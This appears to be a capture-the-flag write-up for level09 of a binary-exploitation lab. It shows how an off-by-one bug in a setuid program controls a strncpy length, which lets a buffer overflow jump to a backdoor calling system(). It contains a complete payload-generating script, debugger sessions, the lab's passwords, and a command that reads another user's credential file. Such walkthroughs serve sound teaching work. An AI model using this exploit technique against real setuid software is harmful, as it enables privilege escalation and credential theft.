# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level09@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).
This ".pass" file is located at the home root of each (level00 exclu) user.
For this last level you will have to read the ".pass" file of the "end" user.

***********************************

## LOGIN
Login: level09
password : fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S

## Check the home directory and permissions
```bash
 ls -l
total 16
-rwsr-s---+ 1 end users 12959 Oct  2  2016 level09
```
We have an executable file level09 with the SUID bit set, owned by the target user end.

## Try to run the executable
```bash
level09@OverRide:~$ ./level09 
--------------------------------------------
|   ~Welcome to l33t-m$n ~    v1337        |
--------------------------------------------
>: Enter your username
>>: abc
>: Welcome, abc
>: Msg @Unix-Dude
>>: hola
>: Msg sent!
```

The program prompts for a username and then a message.

## Check the file type
```bash
level09@OverRide:~$ file level09 
level09: setuid setgid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0xa1a3a49786f29814c5abd4fc6d7a685800a3d454, not stripped
```
It's a 64-bit ELF executable.

## Decompile the executable 
```bash
scp -P 42420 level09@127.0.0.1:level09 .
```

## Key findings from the C code
```bash
// Simplified relevant parts:
char *set_msg(int64_t base_ptr_handle_msg_buf) {
    char local_msg_buf[1024];
    // ... fgets into local_msg_buf ...
    // Crucial line: copies local_msg_buf to base_ptr_handle_msg_buf (v1 from handle_msg)
    // The size of the copy is determined by an integer read from the stack of handle_msg.
    return strncpy((char *)base_ptr_handle_msg_buf, local_msg_buf, *(int *)(base_ptr_handle_msg_buf + 180));
}

int set_username(int64_t base_ptr_handle_msg_buf) {
    char local_username_buf[140];
    // ... fgets into local_username_buf ...
    // Off-by-one: loop condition i <= 40 copies 41 bytes if input is long enough
    for (int i = 0; i <= 40 && local_username_buf[i]; ++i) {
        *(unsigned char *)(base_ptr_handle_msg_buf + i + 140) = local_username_buf[i];
    }
    // ...
}

int handle_msg() {
    char v1_main_buf[140]; // Main buffer on handle_msg's stack
    // int64_t v2, v3, v4, v5, v6; // Other local vars on stack after v1_main_buf
    // ...
    set_username((int64_t)v1_main_buf);
    set_msg((int64_t)v1_main_buf);
    // ...
}

int secret_backdoor() { // "Win" function
    char cmd_buf[128];
    fgets(cmd_buf, 128, stdin);
    return system(cmd_buf);
}
```

> handle_msg has a primary buffer v1_main_buf[140] and other local variables on its stack.
> set_username is called with a pointer to v1_main_buf. It reads a username into local_username_buf.
> A loop in set_username for (i = 0; i <= 40 ...) copies from local_username_buf to base_ptr_handle_msg_buf + 140 + i. Due to i <= 40, this loop can run 41 times.
The 41st byte of the username (local_username_buf[40]) is written to base_ptr_handle_msg_buf + 140 + 40 = base_ptr_handle_msg_buf + 180.
> set_msg is then called, also with a pointer to v1_main_buf. It reads a message.
> set_msg uses strncpy to copy the message into v1_main_buf. The size argument for strncpy is *(int *)(base_ptr_handle_msg_buf + 180). This is the exact location where the 41st byte of our username was written by set_username.
> By controlling the 41st byte of the username, we control the size of strncpy in set_msg. If we provide a large value (e.g., ASCII for 208, which is \xd0), strncpy will copy a large number of bytes.
> This large copy will overflow v1_main_buf in handle_msg and allow us to overwrite saved registers and the return address on handle_msg's stack.
> There's an unused secret_backdoor function that calls system() with input from fgets. This is our target for a "ret2win" attack.


## Exploit Plan: Off-by-One to Control strncpy Size, then Buffer Overflow to Ret2Win
> Craft Username: Provide 40 'A's, then a character for the 41st byte that will result in a large integer value (e.g., \xd0 for 208). This byte will control the strncpy length.
> Craft Message: This message will be copied by strncpy. It needs to be long enough (controlled by the 41st username byte) to overflow v1_main_buf and overwrite handle_msg's return address.
 . Determine the offset from the start of v1_main_buf to handle_msg's return address.
 . The message will be: JUNK_PADDING (to fill up to return address) + address_of_secret_backdoor.
> Provide Command for secret_backdoor: After the message, provide the command to be executed by system() in secret_backdoor.

## 1. Find Address of secret_backdoor (within GDB)
```bash
level09@OverRide:~$ gdb -q ./level09
(gdb) b main
Breakpoint 1 at 0xaac # <address_of_main>
(gdb) r
# Program starts and hits breakpoint
(gdb) p secret_backdoor
$1 = {<text variable, no debug info>} 0x55555555488c <secret_backdoor> 
(gdb) q
```

Address of secret_backdoor: 0x55555555488c

## 2. Find the Offset to handle_msg's Return Address

his is the offset from the beginning of v1_main_buf (where strncpy in set_msg starts copying) to the return address of handle_msg.
The username input will be USERNAME_PART_1 (40 'A's) + SIZE_CONTROL_BYTE (\xd0) + \n.
The message input will be PATTERN_FOR_OFFSET_CALCULATION.

```bash
level09@OverRide:~$ gdb -q ./level09
(gdb) r < <(python -c 'import sys; sys.stdout.buffer.write(b"A"*40 + b"\xff" + b"\n" + b"Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9")')
# The username part uses \xff (255) to maximize the strncpy length for pattern finding.
# The message part is a long unique pattern (e.g., from msf-pattern_create -l 500).
# ...
# Program received signal SIGSEGV, Segmentation fault.
# 0xXXXXXXXXXXXXXXXX in ?? () # EIP overwritten by part of the pattern
(gdb) # Use pattern_offset with the EIP value (e.g., 0x4138674137674136 founf here)
# pattern_offset 0x4138674137674136 -> gives 200
```

The offset from the start of the message buffer (v1_main_buf) to handle_msg's return address is 200 bytes.

## 3. Craft the Full Payload
> Username Part: b"A" * 40 + b"\xd0" + b"\n"
    . 40 'A's for padding.
    . \xd0 (208) as the 41st byte. This sets the strncpy length in set_msg to 208.
> Message Part (for set_msg's strncpy): b"-" * 200 + p64(secret_backdoor_addr) + b"\n"
    . 200 "-" characters as padding to reach the return address.
    . p64(secret_backdoor_addr): The 8-byte address of secret_backdoor (e.g., \x8c\x48\x55\x55\x55\x55\x00\x00).
> Command Part (for secret_backdoor's fgets): b"cat /home/users/end/.pass\n"

## Exploit
Combine all parts and pipe to the program.

```bash
# Python snippet to construct the payload
import sys
import struct

def p64(addr):
    return struct.pack("<Q", addr) # Little-endian 64-bit

username_part = b"A" * 40 + b"\xd0" + b"\n" # \xd0 is 208, a good length for strncpy

# Address from GDB, might vary due to ASLR/PIE. Use the one you found.
secret_backdoor_addr = 0x55555555488c 
message_padding = b"-" * 200
message_part = message_padding + p64(secret_backdoor_addr) + b"\n"

command_part = b"cat /home/users/end/.pass\n"

full_payload = username_part + message_part + command_part
sys.stdout.buffer.write(full_payload)
```

this script can be created in tmp using cat > 'name_of_the_script':
```bash
level09@OverRide:~$ cd /tmp
level09@OverRide:/tmp$ cat > generate_payload_level09.py
import sys
import struct

def p64(addr):
    return struct.pack("<Q", addr)

username_part = b"A" * 40 + b"\xd0" + b"\n"
secret_backdoor_addr = 0x55555555488c # <<< REMPLACE CETTE ADRESSE
message_padding = b"-" * 200
message_part = message_padding + p64(secret_backdoor_addr) + b"\n"
command_part = b"cat /home/users/end/.pass\n"
full_payload = username_part + message_part + command_part

# Check Python version for stdout.buffer
if sys.version_info.major == 3:
    sys.stdout.buffer.write(full_payload)
else:
    sys.stdout.write(full_payload) # For Python 2
level09@OverRide:/tmp$ cat generate_payload_level09.py 
import sys
import struct

def p64(addr):
    return struct.pack("<Q", addr)

username_part = b"A" * 40 + b"\xd0" + b"\n"
secret_backdoor_addr = 0x55555555488c
message_padding = b"-" * 200
message_part = message_padding + p64(secret_backdoor_addr) + b"\n"
command_part = b"cat /home/users/end/.pass\n"
full_payload = username_part + message_part + command_part

# Check Python version for stdout.buffer
if sys.version_info.major == 3:
    sys.stdout.buffer.write(full_payload)
else:
    sys.stdout.write(full_payload) # For Python 2
```

> Execute this python script and pipe its output to ./level09:
```bash
level09@OverRide:/tmp$ chmod +x generate_payload_level09.py
level09@OverRide:/tmp$ cd /home/users/level09/
level09@OverRide:~$ python /tmp/generate_payload_level09.py | ./level09
--------------------------------------------
|   ~Welcome to l33t-m$n ~    v1337        |
--------------------------------------------
>: Enter your username
>>: >: Welcome, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA�>: Msg @Unix-Dude
>>: >: Msg sent!
j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
Segmentation fault (core dumped) 
```

The flag for the end user is printed.

## Get the flag

The flag printed by the exploit is: j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE

## Access user end
```bash
level09@OverRide:~$ su end
Password: 
end@OverRide:~$ ls -la
total 13
dr-xr-x---+ 1 end  end     80 Sep 13  2016 .
dr-x--x--x  1 root root   260 Oct  2  2016 ..
-rw-r--r--  1 end  end    220 Sep 10  2016 .bash_logout
lrwxrwxrwx  1 root root     7 Sep 13  2016 .bash_profile -> .bashrc
-rw-r--r--  1 end  end   3489 Sep 10  2016 .bashrc
-rwsr-s---+ 1 end  users    5 Sep 10  2016 end
-rw-r--r--+ 1 end  end     41 Oct 19  2016 .pass
-rw-r--r--  1 end  end    675 Sep 10  2016 .profile
end@OverRide:~$ cat end 
GG !
```